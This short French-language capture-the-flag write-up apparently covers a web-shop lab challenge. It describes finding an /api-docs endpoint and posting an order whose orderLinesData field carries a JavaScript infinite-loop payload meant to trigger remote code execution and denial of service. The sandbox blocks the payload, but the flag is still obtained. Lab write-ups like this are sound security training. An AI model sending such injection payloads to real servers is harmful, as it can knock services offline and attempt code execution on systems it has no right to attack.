blocked rce  dos

on découvre l'url /api-docs qui nous donne acces à le schema selon lequel son fait les orders et aussi nous permet de placer un order customisé. Donc d'introduire un payload malveillant (dans l'occurrence un boucle infinie)
on remplace le "orderLinesData":[{"productId": 12,"quantity": 10000,"customerReference": ["PO0000001.2", "SM20180105|042"],"couponCode": "pes[Bh.u*t"},{"productId": 13,"quantity": 2000,"customerReference": "PO0000003.4"}] 
par 
"orderLinesData": "(function dos() { while(true); })()" on a un message d'erreur :
"error": {
    "message": "Infinite loop detected - reached max iterations",...
   qui prouve que le site est protégé contre ce genre d'attaques mais on obtient quand meme le flag!
